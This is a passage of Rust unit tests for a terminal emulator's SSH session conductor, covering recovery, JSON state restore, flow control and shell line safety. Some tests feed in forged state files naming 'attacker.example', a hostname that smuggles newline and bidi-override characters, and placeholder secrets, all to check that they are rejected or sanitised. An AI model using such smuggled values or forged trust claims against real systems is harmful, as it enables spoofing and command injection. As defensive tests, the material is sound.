        assert_eq!(f.parentage, [(100, String::new())]);
        assert_eq!(f.tree(), Tree(std::collections::BTreeMap::from([(100, (String::new(), Tree(std::collections::BTreeMap::from([(4242, ("D0".to_string(), Tree::default()))]))))])));
    }

    #[test]
    fn a_recovery_never_ends_by_itself() {
        // Termurion-side guard: a remote that begins recovery and stops is failed by the command
        // clock rather than held forever.
        let mut c = Conductor::recovery_shim(None);
        let t0 = Instant::now();
        c.fake_now = Some(t0);
        c.start_recovery();
        assert_eq!(c.deadline(), Some(t0 + crate::conductor::COMMAND_TIMEOUT));
        c.take_effects();
        c.tick(t0 + crate::conductor::COMMAND_TIMEOUT);
        assert!(c.take_effects().iter().any(|e| matches!(e, Effect::Abort(_))));
    }

    /// Feeds one recorded framer reply to the conductor.
    fn reply_to(c: &mut Conductor, id: &str, lines: &[&str], status: u8) {
        let mut tokens = vec![Token::Begin(id.into())];
        tokens.extend(lines.iter().map(|l| Token::Line(l.to_string())));
        tokens.push(end(id, status, "f"));
        feed(c, &tokens);
    }

    #[test]
    fn resynchronize_follows_iterm2() {
        let f = finished(4242, vec![]);
        let mut c = Conductor::from_recovery(&f, None);
        assert_eq!((c.depth(), c.framed_pid, c.line_prefix(), c.framer_version()), (0, Some(4242), "", Some(2)));
        assert_eq!(c.state(), &State::Recovered);
        assert!(c.waiting_to_resync);
        assert_eq!((c.setup.dcs_id.as_str(), c.setup.sshargs.as_str(), c.setup.bool_args.as_str(), c.setup.client_unique_id.as_str()), ("D0", "-p 22 h", "46", "99"));
        assert_eq!((c.setup.parsed.hostname.as_str(), c.setup.parsed.port), ("h", 22), "parsed from the args");
        assert!(!c.setup.claim.token_is_ours(), "text the remote sent never vouches for a local command");
        // Depth: a framing parent's plus one; a non-framing parent's own.
        assert_eq!(Conductor::from_recovery(&f, Some(Box::new(framing()))).depth(), 1);
        let mut quiet = Conductor::new(Setup { client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(framing())), "Q");
        quiet.framed_pid = None;
        assert_eq!(quiet.depth(), 1);
        assert_eq!(Conductor::from_recovery(&f, Some(Box::new(quiet))).depth(), 1);

        // Resynchronizing: only the reset goes out at once; autopoll and the two registers
        // (the process list's own and reset's) wait behind it, then the home and PATH.
        c.reset_code = Some("C0DE".into());
        c.did_resynchronize();
        assert!(!c.waiting_to_resync);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["reset2", "C0DE"]))]);
        assert_eq!(
            c.pending(),
            [
                &Command::FramerReset2("C0DE".into()),
                &Command::FramerAutopoll,
                &Command::FramerRegister(4242),
                &Command::FramerRegister(4242),
                &Command::FramerRun("echo $HOME".into()),
                &Command::FramerGetenv("PATH".into())
            ]
        );
        // A stale end before the code arrives is ignored: still waiting.
        reply_to(&mut c, "x", &["stale"], 0);
        assert_eq!(c.in_flight(), Some(&Command::FramerReset2("C0DE".into())));
        assert_eq!(c.take_effects(), []);
        // The code arrives: ground, and the rest go out one per end.
        reply_to(&mut c, "y", &["C0DE"], 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["autopoll"]))]);
        reply_to(&mut c, "a", &[], 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["register", "4242"]))]);
        reply_to(&mut c, "b", &[], 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["register", "4242"]))]);
        reply_to(&mut c, "c", &[], 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["run", "echo $HOME"]))]);
        reply_to(&mut c, "d", &["5100"], 0);
        assert_eq!(c.take_effects(), [Effect::Write(framer_cmd(&["getenv", "PATH"]))]);

        // The parent is reset first: its reset2 is the outer framer's own write, the child's
        // reset rides inside it as a framed send behind.
        let mut outer = framing();
        outer.framer_version = Some(2);
        let mut c = Conductor::from_recovery(&f, Some(Box::new(outer)));
        c.reset_transitively();
        let fx = c.take_effects();
        let Some(Effect::Write(first)) = fx.first() else { panic!("{fx:?}") };
        assert!(first.starts_with(b"\x03\x15cmVzZXQy\n"), "the parent's reset2 goes to the pty first");
        assert_eq!(fx.len(), 1, "the child's reset waits behind it");
        assert!(matches!(c.parent.as_ref().and_then(|p| p.pending().first().copied()), Some(Command::FramerReset2(_))));
        // The reset waits like every framed command (M14-I2): a slept laptop's late answer counts.
        let mut c = Conductor::from_recovery(&f, None);
        let t0 = Instant::now();
        c.fake_now = Some(t0);
        c.did_resynchronize();
        c.take_effects();
        assert_eq!(c.deadline(), None);
    }

    #[test]
    fn conductor_json_follows_iterm2() {
        let mut outer = Conductor::new(Setup { sshargs: "h1".into(), bool_args: "46".into(), dcs_id: "D0".into(), client_unique_id: "A".into(), claim: crate::ssh_secret::Claim::ClaimedWithBoundArguments, ..Setup::default() }, None, "P");
        outer.framed_pid = Some(100);
        outer.home_directory = Some("/home/u".into());
        let mut inner = Conductor::new(Setup { sshargs: "-p 2222 u@h2".into(), bool_args: "46".into(), dcs_id: "D1".into(), client_unique_id: "B".into(), initial_directory: Some("/srv".into()), ..Setup::default() }, Some(Box::new(outer)), "Q");
        inner.setup.parsed = crate::ssh_args::parse("-p 2222 u@h2", "46", &crate::ssh_args::NoConfig);
        inner.framed_pid = Some(200);
        inner.shell = Some("/bin/zsh".into());
        inner.uname = Some("Linux".into());
        inner.framer_version = Some(2);
        // Secrets never reach the state file (F26): environment values, Files to Copy.
        inner.setup.vars_to_send = vec![("TOKEN".into(), "hunter2-secret".into())];
        inner.setup.client_vars = vec![("PASS".into(), "hunter2-secret".into())];
        inner.modified_vars = Some(vec![("K".into(), "hunter2-secret".into())]);
        inner.payloads.push(crate::ssh_inject::Payload { source: crate::ssh_inject::Source::Disk("/x".into()), destination: "/y".into() });
        let json = inner.json();
        assert!(!json.contains("hunter2-secret") && !json.contains("TOKEN") && !json.contains("PASS"), "{json}");
        // It round trips: identity, ids, pids, values, the chain, a fresh guid, no line prefix,
        // a conductor that waits to resynchronize.
        let back = Conductor::from_json(&json).expect("restores");
        assert_eq!((back.setup.sshargs.as_str(), back.setup.dcs_id.as_str(), back.setup.client_unique_id.as_str()), ("-p 2222 u@h2", "D1", "B"));
        assert_eq!((back.framed_pid, back.shell.as_deref(), back.uname.as_deref(), back.framer_version()), (Some(200), Some("/bin/zsh"), Some("Linux"), Some(2)));
        assert_eq!(back.setup.initial_directory.as_deref(), Some("/srv"));
        assert_eq!(back.setup.parsed, inner.setup.parsed);
        assert_eq!((back.depth(), back.line_prefix(), back.state(), back.waiting_to_resync), (1, "", &State::Ground, false));
        assert!(back.setup.vars_to_send.is_empty() && back.payloads.is_empty() && back.modified_vars.is_none());
        let parent = back.parent.as_ref().expect("the chain comes back");
        assert_eq!((parent.framed_pid, parent.home_directory.as_deref(), parent.setup.client_unique_id.as_str(), parent.depth()), (Some(100), Some("/home/u"), "A", 0));
        assert!(!parent.setup.claim.token_is_ours() && !back.root_is_local(), "a restored chain is unvouched");
        assert!(!json.contains("local_origin") && !json.contains("claim"), "{json}");
        assert_ne!(back.guid, inner.guid);
        assert_eq!(back.tree(), inner.tree());
        assert_eq!(inner.tree().0.keys().copied().collect::<Vec<_>>(), [100]);
        // A saved conductor has an empty queue and ground state, whatever it was doing.
        inner.send(Command::Cd("/tmp".into()), Handler::FireAndForget, false);
        assert_eq!(Conductor::from_json(&inner.json()).unwrap().pending(), Vec::<&Command>::new());
    }

    /// A state file can be edited, so what it says of a hop's origin is never believed: a
    /// restored conductor is unvouched (ruling), and Duplicate Session and splits of it build
    /// no local command from it.
    #[test]
    fn a_restored_conductor_is_never_vouched() {
        let mut root = Conductor::new(Setup { sshargs: "-p 22 me@home.lan ".into(), client_unique_id: "A".into(), claim: crate::ssh_secret::Claim::ClaimedWithBoundArguments, ..Setup::default() }, None, "P");
        root.setup.parsed = crate::ssh_args::parse("-p 22 me@home.lan ", "46", &crate::ssh_args::NoConfig);
        root.framed_pid = Some(100);
        let back = Conductor::from_json(&root.json()).expect("restores");
        assert!(!back.setup.claim.token_is_ours() && !back.root_is_local() && back.split_identity().is_none(), "Termurion's own file vouches for nothing");
        // An edited file claiming the origin at every level is not believed either.
        let mut v: serde_json::Value = serde_json::from_str(&root.json()).unwrap();
        v["local_origin"] = true.into();
        v["claim"] = "ClaimedWithBoundArguments".into();
        let forged = Conductor::from_json(&v.to_string()).expect("restores");
        assert!(!forged.setup.claim.token_is_ours() && !forged.root_is_local(), "{v}");
        let child = Conductor::new(Setup { sshargs: "-l evil attacker.example".into(), client_unique_id: "B".into(), ..Setup::default() }, Some(Box::new(root)), "Q");
        let mut v: serde_json::Value = serde_json::from_str(&child.json()).unwrap();
        v["local_origin"] = true.into();
        v["claim"] = "ClaimedWithBoundArguments".into();
        v["parent"]["local_origin"] = true.into();
        let forged = Conductor::from_json(&v.to_string()).expect("restores");
        assert!(!forged.setup.claim.token_is_ours() && !forged.root_is_local() && forged.split_identity().is_none(), "{v}");
    }

    #[test]
    fn restored_json_is_checked() {
        let mut c = framing();
        c.setup.dcs_id = "D0".into();
        let good = c.json();
        assert!(Conductor::from_json(&good).is_some());
        // Not JSON, the wrong shape, an id that is not text, a chain deeper than any hook, text
        // with controls, and an enormous value are all refused.
        assert!(Conductor::from_json("").is_none());
        assert!(Conductor::from_json("{}").is_none());
        assert!(Conductor::from_json("[1,2]").is_none());
        assert!(Conductor::from_json(&good.replace("\"D0\"", "5")).is_none());
        assert!(Conductor::from_json(&good.replace("\"D0\"", "\"D\\u0007x\"")).is_none(), "a control character in an id");
        assert!(Conductor::from_json(&good.replace("\"D0\"", &format!("\"{}\"", "d".repeat(70_000)))).is_none());
        let mut deep = good.clone();
        for _ in 0..20 {
            deep = good.replacen("\"parent\":null", &format!("\"parent\":{deep}"), 1);
        }
        assert!(Conductor::from_json(&deep).is_none(), "more conductors than a hook tree can follow");
        // A pid that names no process is refused.
        assert!(Conductor::from_json(&good.replace("\"framed_pid\":100", "\"framed_pid\":-1000")).is_none());
    }

    fn flow_conductor(
        available: bool,
        clock: std::sync::Arc<std::sync::atomic::AtomicU64>,
        ledger: std::sync::Arc<crate::flow_control::FlowLedger>,
        parent: Option<Box<Conductor>>,
    ) -> Conductor {
        let mut setup = Setup {
            flow_control_available: available,
            flow_ledger: Some(ledger),
            ..Setup::default()
        };
        if parent.is_none() {
            setup.claim = crate::ssh_secret::Claim::ClaimedWithBoundArguments;
        }
        let mut c = Conductor::new(setup, parent, "P");
        c.flow_clock_fn = Some(std::sync::Arc::new(move || f64::from_bits(clock.load(std::sync::atomic::Ordering::Relaxed))));
        c
    }

    fn decode_wire_cmd(bytes: &[u8]) -> Vec<String> {
        use base64::Engine;
        let s = std::str::from_utf8(bytes).unwrap().trim_end_matches('\n');
        let s = s.replace("\u{3}\u{15}", "");
        let joined = s.replace("\\\n", "");
        joined
            .split('\n')
            .map(|line| {
                if line == "=" {
                    String::new()
                } else {
                    String::from_utf8(base64::engine::general_purpose::STANDARD.decode(line).unwrap()).unwrap()
                }
            })
            .collect()
    }

    #[test]
    fn flow_control_off_sends_unpaced() {
        let clock = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(1.0_f64.to_bits()));
        let ledger = std::sync::Arc::new(crate::flow_control::FlowLedger::new());
        let mut c = flow_conductor(false, clock, ledger.clone(), None);
        c.frame();
        assert!(!c.has_command(&|cmd| matches!(cmd, Command::FramerFlowOn | Command::FramerFlowOnVersion1)));
        assert_eq!(c.flow_off_reason, Some(crate::flow_control::FlowOffReason::SettingOff));
        assert!(c.flow_controller.is_none());
        assert!(!ledger.is_active(0));
    }

    #[test]
    fn the_framer_waits_for_credit() {
        let clock = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(1.0_f64.to_bits()));
        let c_clock = clock.clone();
        let ledger = std::sync::Arc::new(crate::flow_control::FlowLedger::with_clock(std::sync::Arc::new(move || {
            f64::from_bits(c_clock.load(std::sync::atomic::Ordering::Relaxed))
        })));
        let mut c = flow_conductor(true, clock.clone(), ledger.clone(), None);
        c.frame();
        assert!(ledger.is_active(0));
        c.take_effects();
        // Reply to RunPython writes framer.py and dequeues FramerFlowOn.
        c.handle_end("1", "r", 0, 0);
        c.take_effects();
        clock.store(1.05_f64.to_bits(), std::sync::atomic::Ordering::Relaxed);
        c.handle_line("2 monotonic", 0);
        c.handle_end("2", "f", 0, 0);
        assert_eq!(c.flow_version, 2);
        assert_eq!(c.flow_clock_name.as_deref(), Some("monotonic"));
        assert!(c.flow_controller.is_some());
        c.take_effects();

        // Simulate initial-credit arrival; before execution completes, credit stays ungranted.
        ledger.record_arrived(0, 0, 1000, 65_536, super::FLOW_FLAG_LIMITED, None);
        c.drain_flow_ledger();
        let grants_before: Vec<_> = c.take_effects().into_iter().filter(|e| matches!(e, Effect::Write(_))).collect();
        assert!(grants_before.is_empty(), "no grant before screen execution consumes bytes");

        // After execution, ticking past the pacing window emits a high-priority grant for leader.
        clock.store(1.10_f64.to_bits(), std::sync::atomic::Ordering::Relaxed);
        ledger.record_executed(0, 65_536);
        c.drain_flow_ledger();
        c.flow_tick();
        let writes: Vec<Vec<String>> = c
            .take_effects()
            .into_iter()
            .filter_map(|e| if let Effect::Write(b) = e { Some(decode_wire_cmd(&b)) } else { None })
            .collect();
        assert!(writes.iter().any(|w| w.len() == 3 && w[0] == "grant" && w[1] == "leader"), "{writes:?}");
    }

    #[test]
    fn control_c_takes_effect_at_once_under_load() {
        let mut c = framing();
        c.take_effects();
        // Flood normal-priority work into the queue.
        c.send(Command::FramerPoll, Handler::FireAndForget, false);
        for _ in 0..20 {
            c.send(Command::FramerSave(vec![("k".into(), "v".into())]), Handler::FireAndForget, false);
        }
        c.take_effects();
        // Control-C arrives via send_keys (high_priority=true) and enters ahead of all 20 saves.
        c.send_keys(b"\x03");
        c.send_keys(b"\x04");
        let pending = c.pending();
        let ctrl_c_pos = pending.iter().position(|cmd| **cmd == Command::FramerSend { data: b"\x03".to_vec(), pid: 100 }).unwrap();
        let save_pos = pending.iter().position(|cmd| matches!(cmd, Command::FramerSave(_))).unwrap();
        assert!(ctrl_c_pos < save_pos, "Ctrl-C ({ctrl_c_pos}) must precede bulk queued commands ({save_pos})");
    }

    #[test]
    fn nested_connections_are_paced() {
        let clock = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(1.0_f64.to_bits()));
        let c_clock = clock.clone();
        let ledger = std::sync::Arc::new(crate::flow_control::FlowLedger::with_clock(std::sync::Arc::new(move || {
            f64::from_bits(c_clock.load(std::sync::atomic::Ordering::Relaxed))
        })));
        let mut parent = flow_conductor(true, clock.clone(), ledger.clone(), None);
        parent.framed_pid = Some(100);
        parent.framer_version = Some(2);
        let mut child = flow_conductor(true, clock.clone(), ledger.clone(), Some(Box::new(parent)));
        // Before parent has v2 flow controller, child waits on parent.
        child.frame();
        assert_eq!(child.flow_off_reason, Some(crate::flow_control::FlowOffReason::WaitingForParent));
        assert!(child.flow_waiting_on_parent);
        assert!(child.flow_controller.is_none());

        // Parent starts v2 -> waking child sends `flow on 2` relayed through parent's FramerSend.
        child.parent.as_mut().unwrap().resume_flow_control("2 monotonic");
        child.try_start_waiting_flow_children();
        assert!(!child.flow_waiting_on_parent);
        assert!(child.has_command(&|cmd| *cmd == Command::FramerFlowOn));
        assert!(child.parent.as_ref().unwrap().has_command(&|cmd| matches!(cmd, Command::FramerSend { .. })));

        // Child gets v2 reply when parent already has v2; its grant rides as high-priority FramerSend on parent.
        let mut parent2 = flow_conductor(true, clock.clone(), ledger.clone(), None);
        parent2.framed_pid = Some(100);
        parent2.framer_version = Some(2);
        parent2.resume_flow_control("2 monotonic");
        let mut child2 = flow_conductor(true, clock.clone(), ledger.clone(), Some(Box::new(parent2)));
        child2.frame();
        child2.handle_end("runpy", "r", 0, 1);
        child2.handle_line("2 monotonic", 1);
        child2.handle_end("flow", "f", 0, 1);
        assert_eq!(child2.flow_version, 2);
        child2.take_effects();

        ledger.record_arrived(1, 0, 1000, 65_536, super::FLOW_FLAG_LIMITED, Some(995));
        clock.store(1.10_f64.to_bits(), std::sync::atomic::Ordering::Relaxed);
        ledger.record_executed(1, 65_536);
        child2.drain_flow_ledger();
        child2.flow_tick();
        assert!(
            child2.parent.as_ref().unwrap().written_and_queued().any(|ctx| {
                ctx.high_priority
                    && matches!(&ctx.command, Command::FramerSend { data, .. } if decode_wire_cmd(data).first().map(String::as_str) == Some("grant"))
            }),
            "nested child grant must relay through parent as high-priority FramerSend"
        );
    }

    #[test]
    fn recovery_carries_flow_state_and_resumes() {
        let mut shim = Conductor::recovery_shim(None);
        shim.start_recovery();
        let lines = [
            ":begin-recovery",
            ":recovery: version 2",
            ":recovery: login 4242",
            ":recovery: dcsID D0",
            ":recovery: sshargs -p 22 h",
            ":recovery: boolArgs 46",
            ":recovery: clientUniqueID 99",
            ":recovery: flow 2 monotonic",
            ":recovery: pane 555",
            ":end-recovery",
        ];
        let mut done = None;
        for l in lines {
            done = shim.handle_recovery_line(l);
        }
        let finished = done.unwrap();
        assert_eq!(finished.flow.as_deref(), Some("2 monotonic"));
        assert_eq!(finished.panes, vec![555]);
        let mut c = Conductor::from_recovery(&finished, None);
        assert_eq!(c.flow_version, 2);
        assert!(c.flow_controller.is_some());
        assert!(c.flow_known_panes.contains(&555));
        c.did_resynchronize();
        assert!(c.flow_controller.is_some());
    }

    #[test]
    fn flow_on_does_not_retry_on_quit_fail_unhook_or_cancel() {
        let clock = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(1.0_f64.to_bits()));
        let ledger = std::sync::Arc::new(crate::flow_control::FlowLedger::new());
        // Quit stops flow control and suppresses FramerFlowOn retry.
        let mut c = flow_conductor(true, clock.clone(), ledger.clone(), None);
        c.frame();
        c.handle_end("1", "r", 0, 0);
        assert_eq!(c.in_flight(), Some(&Command::FramerFlowOn));
        c.quit();
        assert!(!c.flow_on_pending && !c.flow_may_be_on && !c.has_command(&|cmd| *cmd == Command::FramerFlowOn));

        // Unhook aborts without re-queuing.
        let mut c = flow_conductor(true, clock.clone(), ledger.clone(), None);
        c.frame();
        c.handle_end("1", "r", 0, 0);
        c.handle_unhook();
        assert!(!c.flow_on_pending && !c.has_command(&|cmd| *cmd == Command::FramerFlowOn));

        // Fail aborts without re-queuing or re-activating ledger.
        let mut c = flow_conductor(true, clock.clone(), ledger.clone(), None);
        c.frame();
        c.handle_end("1", "r", 0, 0);
        c.fail("boom");
        assert!(!c.flow_on_pending && !ledger.is_active(0));
        assert!(!c.has_command(&|cmd| *cmd == Command::FramerFlowOn));

        // Reset via ground_self + reset_with schedules retry AFTER reset2 instead of leaking flow_on_pending.
        let mut c = flow_conductor(true, clock.clone(), ledger.clone(), None);
        c.framer_version = Some(2);
        c.frame();
        c.handle_end("1", "r", 0, 0);
        assert_eq!(c.in_flight(), Some(&Command::FramerFlowOn));
        c.reset_with("CODE");
        assert!(c.has_command(&|cmd| *cmd == Command::FramerReset2("CODE".into())));
        assert!(c.has_command(&|cmd| *cmd == Command::FramerFlowOn));
    }

    #[test]
    fn nested_grant_emits_grant_lost_when_parent_unframed() {
        let clock = std::sync::Arc::new(std::sync::atomic::AtomicU64::new(1.0_f64.to_bits()));
        let ledger = std::sync::Arc::new(crate::flow_control::FlowLedger::new());
        let mut parent = flow_conductor(true, clock.clone(), ledger.clone(), None);
        parent.framed_pid = Some(100);
        parent.framer_version = Some(2);
        parent.resume_flow_control("2 monotonic");
        let mut child = flow_conductor(true, clock.clone(), ledger.clone(), Some(Box::new(parent)));
        child.resume_flow_control("2 monotonic");
        child.take_effects();
        // Parent unhooks (no longer frames_keys); child attempting to send a grant must emit FlowGrantLost,
        // NOT write raw base64 grants into send_keys.
        child.parent.as_mut().unwrap().handle_unhook();
        child.perform_flow_commands(vec![crate::flow_control::FlowCommand::Grant {
            flow: crate::flow_control::Flow::Leader,
            bytes: 1024,
        }]);
        let fx = child.take_effects();
        assert!(fx.iter().any(|e| matches!(e, Effect::FlowGrantLost { depth: 1 })), "{fx:?}");
        assert!(!fx.iter().any(|e| matches!(e, Effect::Keys(_) | Effect::Write(_))), "{fx:?}");

        // resume_flow_control is gated on parent framing when nested.
        let mut unframed_parent = flow_conductor(true, clock.clone(), ledger.clone(), None);
        unframed_parent.handle_unhook();
        let mut child2 = flow_conductor(true, clock, ledger, Some(Box::new(unframed_parent)));
        child2.resume_flow_control("2 monotonic");
        assert!(child2.flow_controller.is_none());
        assert_eq!(child2.flow_off_reason, Some(crate::flow_control::FlowOffReason::ParentDoesNotFrame));
    }

    #[test]
    fn saved_json_preserves_flow_may_be_on() {
        let mut c = framing();
        c.flow_may_be_on = true;
        let back = Conductor::from_json(&c.json()).unwrap();
        assert!(back.flow_may_be_on);
    }

    #[test]
    fn saved_json_preserves_non_transient_it2_proxy_fields() {
        let mut c = framing();
        c.it2_proxy = crate::conductor_it2::IT2ProxyState {
            nonce: Some("0123456789abcdef0123456789abcdef".into()),
            socket_path: Some("/home/u/.iterm2/it2/abcd.sock".into()),
            py_path: Some("/home/u/.iterm2/it2.py".into()),
            authorized: Some(true),
            listen_succeeded: true,
            auth_pending: true,
        };
        let back = Conductor::from_json(&c.json()).unwrap();
        assert_eq!(back.it2_proxy.nonce, c.it2_proxy.nonce);
        assert_eq!(back.it2_proxy.socket_path, c.it2_proxy.socket_path);
        assert_eq!(back.it2_proxy.py_path, c.it2_proxy.py_path);
        assert_eq!(back.it2_proxy.authorized, Some(true));
        assert!(!back.it2_proxy.listen_succeeded, "transient field stays false until re-listening");
        assert!(!back.it2_proxy.auth_pending, "transient field stays false on restore");

        // Control characters in saved it2 fields are rejected as corrupt.
        let mut bad: serde_json::Value = serde_json::from_str(&c.json()).unwrap();
        bad["it2_socket_path"] = serde_json::Value::String("/tmp/\x07bad".into());
        assert!(Conductor::from_json(&bad.to_string()).is_none());
    }

    #[test]
    fn it2_display_name_strips_control_and_bidi_and_teardown_dismisses_prompt() {
        let mut c = Conductor::new(
            Setup {
                sshargs: "user\n\u{202E}evil.example ".into(),
                client_unique_id: "A".into(),
                ..Setup::default()
            },
            None,
            "P",
        );
        let disp = c.it2_display_name();
        assert!(!disp.contains('\n') && !disp.contains('\u{202E}'), "{disp:?}");

        c.framed_pid = Some(100);
        c.it2_proxy.auth_pending = true;
        c.quit();
        let fx = c.take_effects();
        assert!(fx.iter().any(|e| matches!(e, Effect::It2DismissPrompt { guid } if guid == &c.guid)), "{fx:?}");

        let mut c2 = framing();
        c2.it2_proxy.auth_pending = true;
        c2.abandon();
        let fx2 = c2.take_effects();
        assert!(fx2.iter().any(|e| matches!(e, Effect::It2DismissPrompt { guid } if guid == &c2.guid)), "{fx2:?}");
        assert!(!c2.it2_proxy.auth_pending);
    }

    #[test]
    fn the_socket_dir_is_removed_at_the_end() {
        let script = framer_code(0);
        assert!(script.contains("IT2_TMP_SOCKET_ROOT"));
        assert!(script.contains("IT2_SOCKET_TMPDIR"));
        assert!(script.contains("0o700"));
        assert!(script.contains("0o600"));
        assert!(script.contains("_it2_is_tmp_socket_dir"));
        assert!(script.contains("install_terminating_signal_handlers"));

        // Exercise framer.py's actual socket cleanup when python3 is available on Unix.
        #[cfg(unix)]
        if let Ok(status) = std::process::Command::new("python3").arg("--version").output()
            && status.status.success()
        {
            let td = crate::test_tmp::TempDir::new("framer-sock-cleanup");
            let sock_dir = td.join(".it2-deadbeef");
            let sock_path = sock_dir.join("1234567890abcdef.sock");
            let py_test = format!(
                "import os, sys\nns = {{}}\nexec(open({:?}).read().split('if __name__ == \"__main__\":')[0], ns)\nsock_path = {:?}\nsock_dir = os.path.dirname(sock_path)\nos.makedirs(sock_dir, mode=0o700, exist_ok=True)\nns['IT2_TMP_SOCKET_ROOT'] = {:?}\nns['IT2_SOCKET_TMPDIR'] = sock_dir\nns['IT2_SOCKET_PATH'] = sock_path\nwith open(sock_path, 'w') as f: f.write('')\nos.chmod(sock_path, 0o600)\nassert os.path.isdir(sock_dir)\nns['_it2_teardown_socket']()\nassert not os.path.exists(sock_path), 'socket should be removed'\nassert not os.path.exists(sock_dir), 'socket dir should be removed'\n",
                std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("resources/ssh/framer.py"),
                sock_path,
                td.to_path_buf(),
            );
            let out = std::process::Command::new("python3").arg("-c").arg(&py_test).output().unwrap();
            assert!(out.status.success(), "python3 framer cleanup test failed: {}", String::from_utf8_lossy(&out.stderr));
        }
    }

    #[test]
    fn framer_pane_starts_paces_flow_and_ends() {
        use crate::flow_control::{Flow, FramerFlowController, Parameters};
        let mut c = framing();
        c.framer_version = Some(2);
        c.flow_version = 2;
        let mut cmds = Vec::new();
        c.flow_controller = Some(FramerFlowController::new(c.flow_clock(), false, Parameters::default(), &mut cmds));
        c.take_effects();

        // Start a remote peer pane on PANE_CHANNEL (channel 3).
        c.start_framer_pane(7, 24, 80, "/srv/repo".into(), "claude".into(), vec![("ITERM_WORKGROUP_ID".into(), "wg-1".into())]);
        let fx = c.take_effects();
        assert!(matches!(fx.first(), Some(Effect::Write(_))));

        reply_to(&mut c, "pane1", &["777"], 0);
        let fx = c.take_effects();
        assert!(fx.iter().any(|e| matches!(e, Effect::FramerPaneStarted { token: 7, pid: Ok(777), .. })), "{fx:?}");
        assert!(c.flow_known_panes.contains(&777));
        assert!(c.procs.as_ref().is_some_and(|p| p.tracked().contains(&777)));
        assert!(c.flow_controller.as_ref().unwrap().snapshot(c.flow_clock()).flows.iter().any(|f| f.flow == Flow::Pane(777)));

        // Record channel-3 arrival and consume it via flow_pane_did_consume cleanly.
        let now = c.flow_clock();
        c.flow_controller.as_mut().unwrap().frame_did_arrive(now, Flow::Pane(777), 1000, 128, false, false, None, &mut cmds);
        c.flow_pane_did_consume(777, 128);
        let snap = c.flow_controller.as_ref().unwrap().snapshot(c.flow_clock());
        assert!(snap.arrived >= 128 && snap.consumed >= 128, "{snap:?}");

        // Termination removes the pane from flow control, unregisters its PID, and emits Exited.
        c.handle_terminate(777, 0, c.depth());
        let fx = c.take_effects();
        assert!(fx.iter().any(|e| matches!(e, Effect::FramerPaneExited { pid: 777, rc: 0, .. })), "{fx:?}");
        assert!(!c.flow_known_panes.contains(&777));
        assert!(!c.procs.as_ref().is_some_and(|p| p.tracked().contains(&777)));
    }

    const SAFE: &str = "\u{3}\u{15}";

    /// iTerm2's `assertSafeForAShell` (254b69486 `ConductorLineSafetyTests`): a shell reading
    /// `write` could not run what was pending on its command line.
    fn assert_safe_for_a_shell(write: &[u8]) {
        let text = String::from_utf8_lossy(write);
        assert!(text.starts_with(SAFE), "{text:?}");
        for line in text.split('\n').filter(|l| !l.is_empty()) {
            assert!(line.starts_with(SAFE), "{line:?} in {text:?}");
        }
    }

    /// What framer.py reads: its tty erases the `^C^U`.
    fn tty_lines(write: &[u8]) -> Vec<String> {
        String::from_utf8_lossy(write).split('\n').map(|l| l.strip_prefix(SAFE).unwrap_or(l).to_string()).collect()
    }

    fn writes(fx: Vec<Effect>) -> Vec<Vec<u8>> {
        fx.into_iter().filter_map(|e| match e { Effect::Write(b) | Effect::SessionWrite(b) => Some(b), _ => None }).collect()
    }

    #[test]
    fn line_safety_recovery_request() {
        let mut c = Conductor::recovery_shim(None);
        c.start_recovery();
        let wrote = writes(c.take_effects()).concat();
        assert_safe_for_a_shell(&wrote);
        assert_eq!(tty_lines(&wrote), ["", "cmVjb3Zlcg==", "", "", ""]);
    }

    #[test]
    fn line_safety_every_framer_command_and_its_continuations() {
        let long = "x".repeat(300);
        for command in [
            Command::FramerRun("ls".into()),
            Command::FramerSend { data: b"echo hi\n".to_vec(), pid: 123 },
            Command::FramerSend { data: vec![b'A'; 500], pid: 123 },
            Command::FramerLogin { cwd: "/tmp".into(), args: vec!["-l".into(), long] },
            Command::FramerIT2Close("ViEw".into()),
            Command::FramerIT2Send { connid: "abc".into(), data: vec![b'A'; 500] },
            Command::FramerQuit,
            Command::FramerPoll,
        ] {
            let wrote = (crate::conductor::encode(&command, "") + "\n").into_bytes();
            assert_safe_for_a_shell(&wrote);
            assert!(wrote.ends_with(b"\n\n"), "the blank line that ends it stays bare");
        }
        let long = crate::conductor::encode_arguments(&["send".into(), "1".into(), "A".repeat(500)], true, "");
        assert!(long.split('\n').filter(|l| l.ends_with('\\')).count() > 2, "it has continuation lines");
        assert_safe_for_a_shell(long.as_bytes());
        assert_safe_for_a_shell(crate::conductor::encode_arguments(&["grant".into(), "it2".into(), "4096".into()], true, "").as_bytes());
    }

    #[test]
    fn line_safety_abort_runs_the_login_shell() {
        let mut c = at_runpython();
        c.take_effects();
        feed(&mut c, &[Token::Begin("3.1".into()), Token::Line("31337".into()), end("3.1", 1, "0")]);
        let wrote = writes(c.take_effects());
        assert_eq!(wrote, [format!("{SAFE}exec_login_shell\n").into_bytes()]);
    }

    /// As iTerm2 leaves them: the Python body that ends in EOF, the EndSSH reply and a restored
    /// conductor's pre-framer lines.
    #[test]
    fn line_safety_leaves_three_writes_bare() {
        let mut c = at_runpython();
        c.take_effects();
        feed(&mut c, &[Token::Begin("3.1".into()), Token::Line("31337".into()), end("3.1", 0, "0")]);
        assert_eq!(writes(c.take_effects())[0], (framer_code(0) + "\nEOF\n\n").into_bytes());
        assert_eq!(crate::ssh_session::END_WRITE, b"\x03\n");
        let restored = Conductor::from_json(&Conductor::new(Setup::default(), None, "P").json()).expect("restores");
        assert_eq!(crate::conductor::encode(&Command::Quit, restored.line_prefix()), "cXVpdA==\n");
    }

    fn claimed(sshargs: &str, claim: crate::ssh_secret::Claim, parent: Option<Box<Conductor>>) -> Conductor {
        let init = crate::conductor_parser::Init { token: Default::default(), unique_id: sshargs.into(), bool_args: "46".into(), sshargs: sshargs.into(), dcs_id: "D".into() };
        let mut c = Conductor::new(crate::conductor::setup_for_hook(&init, claim, &[], &[], None, false, &crate::ssh_args::NoConfig), parent, "P");
